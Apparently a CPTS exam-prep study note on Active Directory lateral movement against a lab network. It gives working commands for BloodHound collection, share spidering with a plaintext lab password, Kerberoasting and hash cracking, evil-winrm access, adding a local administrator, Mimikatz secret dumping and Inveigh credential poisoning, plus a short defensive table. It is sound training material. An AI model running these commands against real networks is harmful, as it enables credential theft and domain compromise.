---
tags:
  - cpts
  - penetration-testing
  - "Lateral Movement"
date: "{{DATE}}"
status: complete
difficulty: advanced

---

# Lateral Movement

> **🎯 Objective:** Understand the techniques used for lateral movement in Active Directory environments.

---

## 📋 Overview

**Lateral Movement** involves leveraging domain credentials to enumerate Active Directory, discover file shares, perform Kerberoasting attacks, and escalate privileges across multiple hosts. Tools like BloodHound are used for attack path discovery, while post-exploitation techniques ensure comprehensive domain compromise.

### Key Concepts:
- **BloodHound AD Enumeration**
- **File Share Hunting**
- **Kerberoasting Attack**
- **Password Spraying Campaign**
- **WinRM Access Discovery**

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# BloodHound data collection (from SYSTEM shell on DEV01)
SharpHound.exe -c All
```

### Service-Specific Enumeration
```bash
# Share discovery and enumeration with CrackMapExec
proxychains crackmapexec smb 172.16.8.3 -u ssmalls -p Str0ngpass86! -M spider_plus --share 'Department Shares'
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Weak Kerberos Authentication Configuration | Compromised service accounts | High |
| Excessive Active Directory Group Privileges | Unauthorized access to critical systems | Medium |
| Outdated Credentials in Scripts and Config Files | Legacy credentials exposed | Low |

### Misconfiguration Checklist
- [ ] ForceChangePassword rights over standard users
- [ ] Domain Users group membership with RDP access
- [ ] Unattended installation files containing passwords
- [ ] LLMNR/NBT-NS poisoning enabled

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: BloodHound AD Enumeration
```bash
# SharpHound execution (from SYSTEM shell on DEV01)
SharpHound.exe -c All
```

### Attack Vector 2: File Share Hunting
```bash
# Enhanced enumeration with CrackMapExec
proxychains crackmapexec smb 172.16.8.3 -u ssmalls -p Str0ngpass86! -M spider_plus --share 'Department Shares'
```

### Attack Vector 3: Kerberoasting Attack
```powershell
# SPN account discovery with PowerView
Get-DomainUser * -SPN | Select samaccountname

# Ticket extraction and hash cracking
Get-DomainUser * -SPN -verbose | Get-DomainSPNTicket -Format Hashcat | Export-Csv .\ilfreight_spns.csv -NoTypeInformation
hashcat -m 13100 ilfreight_spns /usr/share/wordlists/rockyou.txt
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# WinRM port enumeration and authentication
proxychains nmap -sT -p 5985 172.16.8.50
proxychains evil-winrm -i 172.16.8.50 -u backupadm

# Local privilege escalation with Sysax Automation
type c:\panther\unattend.xml
net localgroup administrators ilfserveradm /add
```

### Persistence & Lateral Movement
```bash
# Credential harvesting with Mimikatz
mimikatz.exe
privilege::debug
token::elevate
lsadump::secrets

# Network credential harvesting with Inveigh
Import-Module .\Inveigh.ps1
Invoke-Inveigh -ConsoleOutput Y -FileOutput Y
```

---

## 🗺️ Exam Mental Model

```text
Lateral Movement -> BloodHound AD Enumeration -> File Share Hunting -> Kerberoasting Attack -> WinRM Access Discovery -> Privilege Escalation Paths -> Persistence & Lateral Movement
```

> [!SUCCESS] Rule of Thumb for Lateral Movement
> Always document discovered credentials and attack paths to maintain operational security.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| ForceChangePassword abuse | Monitor AD logs for unusual password changes | Implement least privilege principles |
| Unattended installation files with passwords | Regularly audit configuration files | Remove credentials from scripts and config files |
| Kerberoasting attacks | Enable Kerberos ticket logging | Strengthen service account passwords |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Use BloodHound for attack path discovery.
> 2. Enumerate file shares to find sensitive credentials.
> 3. Perform Kerberoasting attacks on SPN accounts.

---

## 🔗 Related Topics

- [[Active Directory Enumeration]]
- [[Post-Exploitation Techniques]]
- [[Credential Harvesting]]

---

## 🧪 Practice

- [ ] HTB Room: Lateral Movement
- [ ] CTF Challenge: BloodHound Attack Path Discovery
- [ ] Reproduce WinRM exploitation without tools